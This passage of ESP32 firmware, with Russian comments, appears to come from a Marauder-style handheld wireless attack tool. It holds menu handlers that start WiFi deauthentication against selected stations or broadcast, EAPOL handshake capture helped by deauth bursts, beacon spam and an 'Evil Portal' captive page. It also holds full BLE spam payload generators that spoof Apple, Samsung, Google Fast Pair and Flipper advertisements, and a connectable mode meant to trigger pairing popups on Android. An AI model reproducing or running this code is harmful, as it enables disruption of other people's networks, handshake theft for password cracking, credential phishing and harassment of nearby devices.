  SubMenu& sm = SUB_MENUS[curSubIdx];
  sm.sel = carouselIdx(sm.sel, sm.count, d);
  drawSection();
}

void onSelect() {
  switch (curScreen) {
    case SCR_MENU:
      openSection(menuIdx);
      break;
    case SCR_SUB: {
      const SubMenu& sm = SUB_MENUS[curSubIdx];
      int i = sm.sel;
      if (curSubIdx == 0) {           // WiFi
        switch (i) {
          case 0: startWifiScan(); break;
          case 1: openBeaconMenu(); break;
          case 2: startDeauthScan(); break;
          case 3: openApMenu(); break;
          case 4: startEapolScanMode(); break;
          case 5: startProbeSniff(); break;
          case 6: openPMMenu(); break;
          case 7: openEPMenu(); break;
          default: showTodo(); break;
        }
      } else if (curSubIdx == 1) {    // Bluetooth
        if (i == 0) startBLEScan();
        else openBLESpamMenu();
      } else if (curSubIdx == 3) {    // Settings
        openSettings();
      } else {                        // Antenna: TODO до прибытия железа 17.12
        showTodo();
      }
      break;
    }
    case SCR_BEACON_MENU:
      if (subSel == 0) startBeaconSpam();     // START
      else if (subSel == 1) editBeaconCount();
      else if (subSel == 2) editBeaconInterval();
      else if (subSel == 3) editBeaconPower();
      break;
    case SCR_AP_MENU:
      if (subSel == 0) startCreateAP();       // START
      else if (subSel == 1) editApSSID();
      else if (subSel == 2) editApPass();
      else if (subSel == 3) showApIP();       // показать IP
      else if (subSel == 4) genApPassword();  // сгенерировать пароль
      break;
    case SCR_WIFI_SCAN:
      // Просмотр: OK на пустом экране = повторить скан;
      // в EAPOL-режиме OK на точке = запустить сниффер на её канале
      if (scanInProgress) break;
      if (scanEmpty) rescanWifi();
      else if (eapolScanMode) startEapolSniff(wifiSelected);
      break;
    case SCR_DEAUTH_SCAN:
      // OK на точке = начать sniffing; OK на пустом экране = повторить скан
      if (scanInProgress) break;
      if (scanEmpty) rescanWifi();
      else openStationList(wifiSelected);
      break;
    case SCR_DEAUTH_STATIONS:
      // OK на устройстве = запустить deauth на него
      // Если выбран последняя позиция (после всех станций) = broadcast
      if (!scanInProgress) {
        if (deauthSelectedStation >= deauthStationCount) {
          startDeauthBroadcast();
        } else {
          startDeauthOnStation(deauthSelectedStation);
        }
      }
      break;
    case SCR_BLE_MENU:
      if (bleMenuIdx == 0) {
        startBLEScan();
      } else {
        openBLESpamMenu();
      }
      break;
    case SCR_BLE_SPAM_MENU:
      startBLESpam(bleSpamType);
      break;
    case SCR_EAPOL_STATIONS:
      // OK: на станции = directed deauth-бурст (надёжнее broadcast для handshake),
      // последняя позиция = broadcast
      if (!scanInProgress) {
        if (deauthSelectedStation >= deauthStationCount) startEapolDeauth(true);
        else startEapolDeauth(false);
      }
      break;
    case SCR_PM_MENU:
      if (subSel == 0) startPacketMonitor();
      else if (subSel == 1) togglePMHop();
      break;
    case SCR_EP_MENU:
      if (subSel == 0) startEvilPortal();
      else if (subSel == 1) editApSSID();
      break;
    case SCR_SETTINGS:
      settingsOk();
      break;
    case SCR_GENPASS:
      // OK = СОХРАНИТЬ кандидат (apPass уже кандидат — сохраняем как есть)
      strlcpy(apPass, passCand, sizeof apPass);
      curScreen = SCR_AP_MENU;
      drawSub();
      break;
    case SCR_APINFO:
      curScreen = SCR_AP_MENU;
      drawSub();
      break;
    default: break;
  }
}

void onBack() {
  // Останавливаем фоновые процессы
  if (scanInProgress) { WiFi.scanDelete(); scanInProgress = false; }
  if (deauthRunning) { stopDeauth(); }
  if (bleSpamRunning) { stopBLESpam(); }
  if (apRunning) {
    WiFi.softAPdisconnect(true);   // выключить AP + радио
    WiFi.mode(WIFI_OFF);
    apRunning = false;
  }

  // EAPOL-сниффер: гасим promiscuous и выходим в список
  if (curScreen == SCR_EAPOL) {
    stopEapolSniff();
    eapolScanMode = false;
    curScreen = SCR_WIFI_SCAN;
    drawWifiResults();
    return;
  }
  if (curScreen == SCR_EAPOL_STATIONS) {
    stopEapolSniff();
    eapolScanMode = false;
    curScreen = SCR_WIFI_SCAN;
    drawWifiResults();
    return;
  }
  // Probe Sniff
  if (curScreen == SCR_PROBE_RUN) {
    stopSniffing();
    curScreen = SCR_SUB;
    drawSection();
    return;
  }
  // Packet Monitor
  if (curScreen == SCR_PM_RUN) {
    stopSniffing();
    curScreen = SCR_PM_MENU;
    openPMMenu();
    return;
  }
  if (curScreen == SCR_PM_MENU) {
    curScreen = SCR_SUB;
    drawSection();
    return;
  }
  // Evil Portal
  if (curScreen == SCR_EP_RUN) {
    stopEvilPortal();
    curScreen = SCR_EP_MENU;
    openEPMenu();
    return;
  }
  if (curScreen == SCR_EP_MENU) {
    curScreen = SCR_SUB;
    drawSection();
    return;
  }
  // Settings → назад в главное меню (раздел открыт из MENU, не из SubMenu)
  if (curScreen == SCR_SETTINGS) {
    curScreen = SCR_MENU;
    drawMenu();
    return;
  }
  // EAPOL-режим на экране списка: BACK полностью гасит режим
  if (curScreen == SCR_WIFI_SCAN && eapolScanMode) {
    eapolScanMode = false;
    curScreen = SCR_SUB;
    drawSection();
    return;
  }
  // Подменю раздела: BACK → главное меню
  if (curScreen == SCR_SUB) {
    curScreen = SCR_MENU;
    drawMenu();
    return;
  }

  // BLE-потоки: BACK из SCR_BLE_SPAM_RUN → SCR_BLE_SPAM_MENU → SCR_BLE_MENU → SCR_MENU
  if (curScreen == SCR_BLE_SPAM_RUN) {
    curScreen = SCR_BLE_SPAM_MENU;
    openBLESpamMenu();
    return;
  }
  if (curScreen == SCR_BLE_SPAM_MENU) {
    curScreen = SCR_BLE_MENU;
    openBLEMenu();
    return;
  }
  if (curScreen == SCR_BLE_SCAN) {
    // Освобождаем BLE-стек целиком (~30-50 КБ RAM): дальше обычно WiFi,
    // двойное давление на heap ни к чему.
    bleRelease();
    curScreen = SCR_BLE_MENU;
    openBLEMenu();
    return;
  }
  if (curScreen == SCR_BLE_MENU) {
    bleRelease();
    curScreen = SCR_MENU;
    drawMenu();
    return;
  }

  // Deauth-потоки: BACK из SCR_DEAUTH_RUN → SCR_DEAUTH_STATIONS → SCR_DEAUTH_SCAN → SCR_MENU
  if (curScreen == SCR_DEAUTH_RUN) {
    curScreen = SCR_DEAUTH_STATIONS;
    drawStationList();
    return;
  }
  if (curScreen == SCR_DEAUTH_STATIONS) {
    curScreen = SCR_DEAUTH_SCAN;
    drawWifiResults();
    return;
  }

  // AP: BACK из SCR_AP_RUN → SCR_AP_MENU
  if (curScreen == SCR_AP_RUN) {
    curScreen = SCR_AP_MENU;
    drawSub();
    return;
  }

  // TODO-экран: BACK → главное меню
  if (curScreen == SCR_TODO) {
    curScreen = SCR_MENU;
    drawMenu();
    return;
  }

  // Info/GenPass: BACK → AP-меню (GenPass BACK = отмена, apPass не тронут)
  if (curScreen == SCR_GENPASS || curScreen == SCR_APINFO) {
    curScreen = SCR_AP_MENU;
    drawSub();
    return;
  }

  curScreen = SCR_MENU;
  drawMenu();
}

// Отдельный экран-заглушка: НЕ подставляет чужое подменю и не трогает
// subItems/subCount (иначе состояние Beacon/AP-меню портилось).
void drawTodo() {
  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString(MENU[menuIdx], 2, 2, 1);
  spr.setTextColor(TFT_WHITE, TFT_BLACK);
  spr.drawString(L("Coming soon...","Skoro..."), 20, 35, 2);
  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString("BACK", 60, HINT_Y, 1);
  spr.pushSprite(0, 0);
}

void showTodo() {
  curScreen = SCR_TODO;
  drawTodo();
}

// ============================ SUBMENU FRAMEWORK ============================
const char* BEACON_ITEMS[]  = {"START", "Count:", "Interval (ms):", "Power:"};
const char* AP_ITEMS[]      = {"START", "SSID:", "Password:", "IP:", "GenPass"};

void enterSub(const char* const* items, int count) {
  subItems = items;
  // Жёсткий кламп: drawSub рисует не больше SUB_CAP строк за кадр
  static constexpr int SUB_CAP = 8;
  subCount = (count > SUB_CAP) ? SUB_CAP : count;
  if (subCount < 0) subCount = 0;
  subSel = 0;
}

void drawSub() {
  int scroll = calcScroll(subSel, subCount, LIST_VISIBLE);
  spr.fillSprite(TFT_BLACK);
  const char* title = (curScreen == SCR_BEACON_MENU) ? "Beacon Spam" : "Create AP";
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString(title, 2, 2, 1);

  for (int i = 0; i < LIST_VISIBLE; i++) {
    int idx = scroll + i;
    if (idx >= subCount) break;
    int y = LIST_TOP + i * LIST_STEP;
    if (idx == subSel) {
      spr.fillRect(0, y - 1, 158, LIST_STEP, TFT_WHITE);
      spr.setTextColor(TFT_BLACK, TFT_WHITE);
    } else {
      spr.setTextColor(TFT_WHITE, TFT_BLACK);
    }

    // Строка + значение. snprintf в стек-буфер: никаких String-аллокаций
    // в куче на кадр (было 2-3 аллокации на строку — фрагментация heap).
    char buf[40];
    buf[0] = '\0';
    if (curScreen == SCR_BEACON_MENU) {
      if (idx == 1)      snprintf(buf, sizeof buf, "Count: %d", beaconCount);
      else if (idx == 2) snprintf(buf, sizeof buf, "Interval: %d ms", beaconInterval);
      else if (idx == 3) snprintf(buf, sizeof buf, "Power: %d dBm", beaconPower);
    } else {
      if (idx == 1)      snprintf(buf, sizeof buf, "SSID: %s", apSSID);
      else if (idx == 2) snprintf(buf, sizeof buf, "Pass: %s", apPass);
      else if (idx == 3) snprintf(buf, sizeof buf, "IP: (show)");
      else if (idx == 4) snprintf(buf, sizeof buf, "GenPass (random)");
    }
    if (!buf[0]) strlcpy(buf, subItems[idx], sizeof buf);
    fitText(buf, sizeof buf, 150);
    spr.drawString(buf, 4, y, 1);
  }

  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString("OK=edit BACK", 4, HINT_Y, 1);
  spr.pushSprite(0, 0);
}

void handleSubNav(int d) {
  if (!d || subCount <= 0) return;
  subSel = carouselIdx(subSel, subCount, d);
  drawSub();
}

void openBeaconMenu() {
  curScreen = SCR_BEACON_MENU;
  enterSub(BEACON_ITEMS, 4);
  drawSub();
}

// ============================ BLE ============================
// BLE инициализация
bool startBLE() {
  if (bleInitialized) return true;

  // Останавливаем AP (apRunning=false) и WiFi перед инициализацией BLE
  stopAP();
  WiFi.mode(WIFI_OFF);
  delay(50);

  bool initResult = NimBLEDevice::init("");
  if (initResult) {
    bleInitialized = true;
    return true;
  }
  return false;
}

// Полное освобождение BLE-стека (~30-50 КБ RAM на WROOM-32 без PSRAM).
// После deinit() указатели NimBLE НЕВАЛИДНЫ — обнуляем обязательно.
void bleRelease() {
  if (!bleInitialized) return;
  if (pBLEScan) pBLEScan->stop();
  NimBLEDevice::deinit(true);
  pBLEScan   = nullptr;
  pBLEServer = nullptr;
  pBLEAdv    = nullptr;
  bleInitialized = false;
  bleScanActive = false;
  bleDirty = false;
}

// BLE Scan callback (пишет из BLE-хост-задачи — держим мьютекс микросекунды,
// НЕ рисуем под мьютексом: SPI push 4..8 мс заблокирует хост, потеря пакетов)
class BLEScanCallbacks : public NimBLEScanCallbacks {
  void onResult(const NimBLEAdvertisedDevice* advertisedDevice) override {
    const uint8_t* mac = advertisedDevice->getAddress().getVal();
    int8_t rssi = advertisedDevice->getRSSI();

    if (xSemaphoreTake(bleMux, pdMS_TO_TICKS(2)) != pdTRUE) return; // не блокируем хост

    // Дедуп по MAC
    int idx = -1;
    for (int i = 0; i < bleDeviceCount; i++) {
      if (memcmp(bleDevices[i].mac, mac, 6) == 0) { idx = i; break; }
    }
    if (idx < 0) {
      if (bleDeviceCount < BLE_MAX_DEVICES) {
        idx = bleDeviceCount++;
      } else {
        // Таблица полна: LRU-вытеснение самого старого (список не замерзает)
        uint32_t oldest = UINT32_MAX; idx = 0;
        for (int i = 0; i < bleDeviceCount; i++)
          if (bleDevices[i].lastSeen < oldest) { oldest = bleDevices[i].lastSeen; idx = i; }
      }
      memset(&bleDevices[idx], 0, sizeof bleDevices[idx]);
      memcpy(bleDevices[idx].mac, mac, 6);
      bleDevices[idx].valid = true;

      // Payload копируем только для нового слота
      const std::vector<uint8_t>& payload = advertisedDevice->getPayload();
      size_t n = std::min(payload.size(), sizeof bleDevices[idx].payload);
      if (n) memcpy(bleDevices[idx].payload, payload.data(), n);
      bleDevices[idx].payloadSize = (uint8_t)n;   // явный каст size_t->uint8_t
    }
    bleDevices[idx].rssi = rssi;
    bleDevices[idx].lastSeen = millis();

    xSemaphoreGive(bleMux);
    bleDirty = true;   // флаг ПОСЛЕ освобождения мьютекса
  }

  void onScanEnd(const NimBLEScanResults& results, int reason) override {
    bleScanActive = false;
    bleDirty = true;  // рисует loop()
  }
};

static BLEScanCallbacks bleScanCB;

// Housekeeping: уплотняем ушедшие (> BLE_STALE_MS) раз в секунду, под мьютексом.
// Без этого список «залипает» на выключенных устройствах.
// ЗАМЕТКА: RPA-адреса ротируются ~раз в 15 мин — один телефон со временем
// появится как новое устройство. Это норма пассивного скана без IRK.
void bleHousekeeping() {
  static uint32_t lastSweep = 0;
  if (curScreen != SCR_BLE_SCAN) return;
  if ((uint32_t)(millis() - lastSweep) < 1000) return;
  lastSweep = millis();

  if (xSemaphoreTake(bleMux, pdMS_TO_TICKS(5)) != pdTRUE) return;
  uint32_t now = millis();
  int w = 0;
  for (int i = 0; i < bleDeviceCount; i++) {
    if ((uint32_t)(now - bleDevices[i].lastSeen) < BLE_STALE_MS) {
      if (w != i) bleDevices[w] = bleDevices[i];
      w++;
    }
  }
  if (w != bleDeviceCount) {
    memset(&bleDevices[w], 0, (bleDeviceCount - w) * sizeof bleDevices[0]);
    bleDeviceCount = w;
    bleDirty = true;
  }
  xSemaphoreGive(bleMux);
}

// Снапшот + отрисовка: loop() забирает копию таблицы под мьютексом,
// рисует СНАПШОТ (длинная отрисовка вне критической секции).
void bleTick(int d) {
  if (bleDirty) {
    bleDirty = false;
    if (xSemaphoreTake(bleMux, pdMS_TO_TICKS(5)) == pdTRUE) {
      bleSnapCount = bleDeviceCount;
      memcpy(bleSnap, bleDevices, bleSnapCount * sizeof bleSnap[0]);
      xSemaphoreGive(bleMux);
      bleDirtyRedraw = true;   // данные обновились — перерисовать список
    }
  }
  if (bleSelectedDevice >= bleSnapCount)
    bleSelectedDevice = (bleSnapCount > 0) ? bleSnapCount - 1 : 0;

  if (d && bleSnapCount > 0) {
    bleSelectedDevice = clampIdx(bleSelectedDevice, bleSnapCount, d);
    drawBLEList();
    return;
  }
  if (bleDirtyRedraw) {
    bleDirtyRedraw = false;
    drawBLEList();
  }
}

// === GATT Pair mode: логирование подключений ===
// ВАЖНО: имя класса не BLEServerCallbacks — в NimBLEDevice.h есть #define BLEServerCallbacks NimBLEServerCallbacks
class MARADERServerCallbacks : public NimBLEServerCallbacks {
  void onConnect(NimBLEServer* pServer, NimBLEConnInfo& connInfo) override {
    __atomic_fetch_add(&bleConnectCount, 1, __ATOMIC_RELAXED);
    bleLastConnect = millis();
  }
  void onDisconnect(NimBLEServer* pServer, NimBLEConnInfo& connInfo, int reason) override {
    // Перезапускаем advertising после дисконнекта (как Marauder)
    if (bleSpamRunning && pBLEAdv) {
      pBLEAdv->start();
    }
  }
};
static MARADERServerCallbacks bleServerCB;

void startBLEScan() {
  if (!startBLE()) {
    spr.fillSprite(TFT_BLACK);
    spr.setTextColor(TFT_RED, TFT_BLACK);
    spr.drawString("BLE init failed", 4, 30, 1);
    spr.pushSprite(0, 0);
    delay(1500);
    curScreen = SCR_BLE_MENU;
    openBLEMenu();
    return;
  }

  if (!pBLEScan) {
    pBLEScan = NimBLEDevice::getScan();
    pBLEScan->setScanCallbacks(&bleScanCB, false);
    pBLEScan->setActiveScan(true);   // активный: scan response даёт имена
    pBLEScan->setInterval(100);
    pBLEScan->setWindow(99);
    pBLEScan->setMaxResults(0);      // не копить в стеке NimBLE: пишем в свою таблицу
  }

  // Останавливаем предыдущий скан: повторный вход при активном скане иначе
  // сбрасывает count, пока колбэк ещё пишет в таблицу.
  if (bleScanActive && pBLEScan) pBLEScan->stop();

  if (xSemaphoreTake(bleMux, pdMS_TO_TICKS(10)) == pdTRUE) {
    memset(bleDevices, 0, sizeof bleDevices);
    bleDeviceCount = 0;
    xSemaphoreGive(bleMux);
  }
  bleSnapCount = 0;
  bleDirtyRedraw = false;
  bleSelectedDevice = 0;
  bleDirty = false;
  bleScanActive = true;

  curScreen = SCR_BLE_SCAN;
  drawBLEList();

  // NimBLE 2.x: длительность в МИЛИСЕКУНДАХ (в 1.x были секунды)
  // clearEvents=0: очищаем события прошлого скана в стеке NimBLE
  if (!pBLEScan->start((uint32_t)bleScanDuration * 1000, false)) {
    bleScanActive = false;
    logErr(-1, "ble start");
    showScanFailed();
  }
}

// Отрисовка по СНАПШОТУ (bleSnap/bleSnapCount), не по живой таблице:
// колбэк NimBLE пишет bleDevices[] параллельно — рисовать по нему нельзя.
void drawBLEList() {
  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);

  if (bleScanActive) {
    spr.drawString(L("BLE Scan...","BLE Skan..."), 2, 2, 1);
    spr.setTextColor(TFT_WHITE, TFT_BLACK);
    snprintf(bleLine, sizeof bleLine, "Found: %d", bleSnapCount);
    spr.drawString(bleLine, 4, 20, 1);
  } else if (bleSnapCount == 0) {
    spr.drawString(L("BLE Devices","BLE Ustroystva"), 2, 2, 1);
    spr.setTextColor(TFT_WHITE, TFT_BLACK);
    spr.drawString(L("No devices found","Ustroystv net"), 4, 20, 1);
  } else {
    spr.drawString(L("BLE Devices","BLE Ustroystva"), 2, 2, 1);

    int scroll = calcScroll(bleSelectedDevice, bleSnapCount, LIST_VISIBLE);
    for (int i = 0; i < LIST_VISIBLE; i++) {
      int idx = scroll + i;
      if (idx >= bleSnapCount) break;
      int y = LIST_TOP + i * LIST_STEP;

      if (idx == bleSelectedDevice) {
        spr.fillRect(0, y - 1, 158, LIST_STEP, TFT_WHITE);
        spr.setTextColor(TFT_BLACK, TFT_WHITE);
      } else {
        spr.setTextColor(TFT_WHITE, TFT_BLACK);
      }

      // Формат: "MAC  RSSI"
      char line[32];
      snprintf(line, sizeof line, "%02X:%02X:%02X:%02X:%02X:%02X %d",
               bleSnap[idx].mac[0], bleSnap[idx].mac[1], bleSnap[idx].mac[2],
               bleSnap[idx].mac[3], bleSnap[idx].mac[4], bleSnap[idx].mac[5],
               bleSnap[idx].rssi);
      spr.drawString(line, 4, y, 1);
    }

    // Индикатор прокрутки
    if (bleSnapCount > LIST_VISIBLE) {
      spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
      char info[12];
      snprintf(info, sizeof info, "%d/%d", bleSelectedDevice + 1, bleSnapCount);
      spr.drawString(info, 128, 2, 1);
    }
  }

  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString("ENC=scroll BACK", 4, HINT_Y, 1);
  spr.pushSprite(0, 0);
}

// BLE Spam payload generators
NimBLEAdvertisementData getBLEPayload(int type) {
  NimBLEAdvertisementData advData;
  uint8_t raw[64];
  int i = 0;

  switch (type) {
    case 0: { // Apple
      if (random(10) > 0) {
        // Apple Action (11 байт)
        raw[i++] = 0x0A;
        raw[i++] = 0xFF;
        raw[i++] = 0x4C;
        raw[i++] = 0x00;
        raw[i++] = 0x0F;
        raw[i++] = 0x05;
        raw[i++] = 0xC0;
        const uint8_t types[] = {0x27, 0x09, 0x02, 0x1e, 0x2b, 0x2f, 0x01, 0x06, 0x20};
        raw[i++] = types[random(sizeof(types))];
        raw[i++] = random(256);
        raw[i++] = random(256);
        raw[i++] = random(256);
        advData.addData(raw, i);
      } else {
        // Apple Device (21 байт)
        raw[i++] = 0x14;
        raw[i++] = 0xFF;
        raw[i++] = 0x4C;
        raw[i++] = 0x00;
        raw[i++] = 0x07;
        raw[i++] = 0x0F;
        raw[i++] = 0x00;
        const uint16_t devTypes[] = {0x0220, 0x0F20, 0x1320, 0x1420, 0x0E20, 0x0A20, 0x0055, 0x0C20, 0x1120, 0x0520, 0x1020, 0x0920, 0x1720, 0x1220, 0x1620};
        uint16_t t = devTypes[random(sizeof(devTypes) / sizeof(devTypes[0]))];
        raw[i++] = (t >> 8) & 0xFF;
        raw[i++] = t & 0xFF;
        raw[i++] = 0xAC;
        raw[i++] = 0x90;
        raw[i++] = 0x85;
        raw[i++] = 0x75;
        raw[i++] = 0x94;
        raw[i++] = 0x65;
        raw[i++] = random(256);
        raw[i++] = random(256);
        raw[i++] = random(256);
        raw[i++] = random(256);
        raw[i++] = random(256);
        raw[i++] = 0x00;
        advData.addData(raw, i);
      }
      break;
    }

    case 1: { // Samsung (15 байт)
      const uint8_t models[] = {0x1A, 0x02, 0x03, 0x06, 0x07, 0x08, 0x09, 0x0B, 0x0C, 0x11, 0x12, 0x14, 0x15, 0x16, 0x17, 0x1B, 0x1C, 0x1D, 0x1E, 0x20};
      raw[i++] = 0x0E;
      raw[i++] = 0xFF;
      raw[i++] = 0x75;
      raw[i++] = 0x00;
      raw[i++] = 0x01;
      raw[i++] = 0x00;
      raw[i++] = 0x02;
      raw[i++] = 0x00;
      raw[i++] = 0x01;
      raw[i++] = 0x01;
      raw[i++] = 0xFF;
      raw[i++] = 0x00;
      raw[i++] = 0x00;
      raw[i++] = models[random(sizeof(models))];
      advData.addData(raw, i);
      break;
    }

    case 2: { // Google Fast Pair (14 байт)
      raw[i++] = 0x03;
      raw[i++] = 0x03;
      raw[i++] = 0x2C;
      raw[i++] = 0xFE;
      raw[i++] = 0x06;
      raw[i++] = 0x16;
      raw[i++] = 0x2C;
      raw[i++] = 0xFE;
      raw[i++] = 0x00;
      raw[i++] = 0xB7;
      raw[i++] = 0x27;
      raw[i++] = 0x02;
      raw[i++] = 0x0A;
      raw[i++] = (random(120) - 100) & 0xFF;  // -100 to +20 dBm
      advData.addData(raw, i);
      break;
    }

    case 3: { // Flipper Zero (31 байт) — точная копия эталона Marauder
      char Name[6];
      const char letters[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZ";
      for (int j = 0; j < 5; j++) Name[j] = letters[random(26)];
      Name[5] = 0;
      raw[i++] = 0x02;  // Flags length
      raw[i++] = 0x01;  // Flags type
      raw[i++] = 0x06;  // Flags value
      raw[i++] = 0x06;  // Name length (5 + type)
      raw[i++] = 0x09;  // Complete Local Name type
      memcpy(&raw[i], Name, 5);
      i += 5;
      raw[i++] = 0x03;  // Incomplete List of 16-bit Service UUIDs length
      raw[i++] = 0x02;  // type
      raw[i++] = 0x80 + (random(3) + 1);  // Service UUID
      raw[i++] = 0x30;
      raw[i++] = 0x02;  // TX Power level length
      raw[i++] = 0x0A;  // TX Power level type
      raw[i++] = 0x00;  // TX Power level value
      raw[i++] = 0x05;  // Manufacturer Specific length
      raw[i++] = 0xFF;  // type
      raw[i++] = 0xBA;  // LSB of Manufacturer ID (Flipper Zero: 0x0FBA)
      raw[i++] = 0x0F;  // MSB
      raw[i++] = 0x4C;
      raw[i++] = 0x75;
      raw[i++] = 0x67;
      raw[i++] = 0x26;
      raw[i++] = 0xE1;
      raw[i++] = 0x80;
      advData.addData(raw, i);
      break;
    }

    case 4: { // BT Names — виден в системном списке Bluetooth на любом Android
      // Flags + Complete Local Name + TX Power (правдоподобное устройство)
      const char* names[] = {"Mi True Wireless", "Redmi Buds 4", "Mi Band 7",
                             "Xiaomi Smart Band", "POCO Phone", "Redmi Note 12",
                             "Mi Tablet 11", "Xiaomi Router", "Mi Smart Watch",
                             "Redmi Pad SE", "Mi Speaker", "Xiaxi Vacuum"};
      int nameCount = sizeof(names) / sizeof(names[0]);
      const char* name = names[random(nameCount)];
      int nameLen = strlen(name);

      // AD Structure 1: Flags (LE General Discoverable + BR/EDR Not Supported)
      raw[i++] = 0x02;
      raw[i++] = 0x01;
      raw[i++] = 0x06;
      // AD Structure 2: Complete Local Name (type 0x09)
      raw[i++] = (uint8_t)(nameLen + 1);
      raw[i++] = 0x09;
      memcpy(&raw[i], name, nameLen);
      i += nameLen;
      // AD Structure 3: TX Power Level (type 0x0A)
      raw[i++] = 0x02;
      raw[i++] = 0x0A;
      raw[i++] = (uint8_t)(random(20) - 10);  // -10..+10 dBm
      advData.addData(raw, i);
      break;
    }

    case 5: { // All — случайный тип (0..4)
      int t = random(5);
      NimBLEAdvertisementData sub = getBLEPayload(t);
      // toString() возвращает hex строку, декодируем обратно
      std::string hexStr = sub.toString();
      i = 0;
      for (size_t j = 0; j < hexStr.length(); j += 3) {
        if (j + 2 >= hexStr.length()) break;
        raw[i++] = (uint8_t)strtol(hexStr.substr(j, 2).c_str(), nullptr, 16);
      }
      advData.addData(raw, i);
      break;
    }

    case 6: { // GATT Pair — connectable advertising с реальными UUID сервисов
      // Эмулируем популярные устройства, которые вызывают pairing popup на Android
      // Варианты: Mi Band (0xFFE0), HC-05 (0x1101), HID Keyboard (0x1812), Heart Rate (0x180D)
      const char* services[] = {"0000ffe0", "00001101", "00001812", "0000180d", "0000180f"};
      const char* names[] = {"Mi Band 7", "HC-05", "Bluetooth Keyboard", "Heart Rate Monitor", "BT Battery"};
      int svcIdx = random(5);

      // Flags: LE General Discoverable + BR/EDR Not Supported
      raw[i++] = 0x02;
      raw[i++] = 0x01;
      raw[i++] = 0x06;

      // Complete Local Name
      int nameLen = strlen(names[svcIdx]);
      raw[i++] = (uint8_t)(nameLen + 1);
      raw[i++] = 0x09;
      memcpy(&raw[i], names[svcIdx], nameLen);
      i += nameLen;

      // TX Power Level
      raw[i++] = 0x02;
      raw[i++] = 0x0A;
      raw[i++] = (uint8_t)(random(20) - 10);  // -10..+10 dBm

      advData.addData(raw, i);

      // Добавляем Service UUID в scan response (через separate scan data)
      // В NimBLE 2.x это делается через pBLEAdv->setScanResponseData()
      // Но для простоты пока добавляем в основной adv data как 16-bit UUID
      // (хотя технически должен быть в scan response, но многие телефоны игнорируют)
      break;
    }
  }

  return advData;
}

void startBLESpam(int type) {
  if (bleSpamRunning) return;   // guard: двойной запуск
  bleSpamType = type;
  if (!startBLE()) {
    spr.fillSprite(TFT_BLACK);
    spr.setTextColor(TFT_RED, TFT_BLACK);
    spr.drawString("BLE init failed", 4, 30, 1);
    spr.pushSprite(0, 0);
    delay(1500);
    curScreen = SCR_BLE_SPAM_MENU;
    openBLESpamMenu();
    return;
  }

  // Генерируем случайный MAC и устанавливаем его (как в Marauder)
  uint8_t mac[6];
  for (int i = 0; i < 6; i++) {
    mac[i] = esp_random() & 0xFF;
  }
  // Устанавливаем старший бит для random static address (требование BLE спецификации)
  mac[5] |= 0xC0;

  NimBLEDevice::setOwnAddrType(BLE_OWN_ADDR_RANDOM);
  NimBLEDevice::setOwnAddr(mac);

  if (!pBLEServer) {
    pBLEServer = NimBLEDevice::createServer();
    if (!pBLEServer) {
      spr.fillSprite(TFT_BLACK);
      spr.setTextColor(TFT_RED, TFT_BLACK);
      spr.drawString("BLE server OOM", 4, 30, 1);
      spr.pushSprite(0, 0);
      delay(1500);
      curScreen = SCR_BLE_SPAM_MENU;
      openBLESpamMenu();
      return;
    }
    pBLEAdv = pBLEServer->getAdvertising();
    if (!pBLEAdv) {
      spr.fillSprite(TFT_BLACK);
      spr.setTextColor(TFT_RED, TFT_BLACK);
      spr.drawString("BLE adv OOM", 4, 30, 1);
      spr.pushSprite(0, 0);
      delay(1500);
      curScreen = SCR_BLE_SPAM_MENU;
      openBLESpamMenu();
      return;
    }
    // Для GATT Pair режима добавляем серверные коллбеки (логирование подключений)
    if (type == 6) {
      pBLEServer->setCallbacks(&bleServerCB, false);
    }
  }

  NimBLEAdvertisementData advData = getBLEPayload(type);
  pBLEAdv->setAdvertisementData(advData);

  // GATT Pair режим: connectable advertising + scan response с Service UUID
  // Это ключевое отличие от пассивного спама: телефон может подключиться,
  // Android покажет pairing popup для известных типов устройств (HR, HID и т.п.)
  if (type == 6) {
    pBLEAdv->setConnectableMode(BLE_GAP_CONN_MODE_UND);   // undirected connectable
    pBLEAdv->setMinInterval(0x30);   // медленнее = лучше обнаруживается телефоном
    pBLEAdv->setMaxInterval(0x50);
    pBLEAdv->setPreferredParams(0x30, 0x50);

    // Scan response: Incomplete List of 16-bit Service UUIDs (type 0x03)
    static const uint16_t gattUuids[] = {0xFFE0, 0x1101, 0x1812, 0x180D, 0x180F};
    int gIdx = esp_random() % 5;
    uint8_t svcRaw[4];
    svcRaw[0] = 0x03;              // length
    svcRaw[1] = 0x03;              // type: Incomplete List of 16-bit Service UUIDs
    svcRaw[2] = gattUuids[gIdx] & 0xFF;
    svcRaw[3] = (gattUuids[gIdx] >> 8) & 0xFF;
    NimBLEAdvertisementData scanResp;
    scanResp.addData(svcRaw, 4);
    pBLEAdv->setScanResponseData(scanResp);
    pBLEAdv->enableScanResponse(true);  // БЕЗ этого scan response не уходит
  } else {
    pBLEAdv->setMinInterval(0x20);
    pBLEAdv->setMaxInterval(0x20);
  }

  bleSpamRunning = true;
  bleSpamLastPacket = 0;
  bleSpamPacketCount = 0;
  bleConnectCount = 0;  // сброс счётчика подключений

  curScreen = SCR_BLE_SPAM_RUN;
  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString("BLE Spam", 2, 2, 1);
  spr.setTextColor(TFT_WHITE, TFT_BLACK);
  spr.drawString("Sending...", 4, 20, 1);
  spr.drawString("HOLD=stop", 4, HINT_Y, 1);
  spr.pushSprite(0, 0);

  pBLEAdv->start();
}

void stopBLESpam() {
  if (!bleSpamRunning) return;
  bleSpamRunning = false;
  if (pBLEAdv) {
    pBLEAdv->stop();
  }
  // Освобождаем BLE-стек (~30-50 КБ RAM) + обнуление указателей — в bleRelease()
  bleRelease();
}

void tickBLESpam() {
  if (!bleSpamRunning) return;

  if ((uint32_t)(millis() - bleSpamLastPacket) < (uint32_t)bleSpamInterval) return;
  bleSpamLastPacket = millis();

  // GATT Pair режим: connectable advertising живой постоянно,
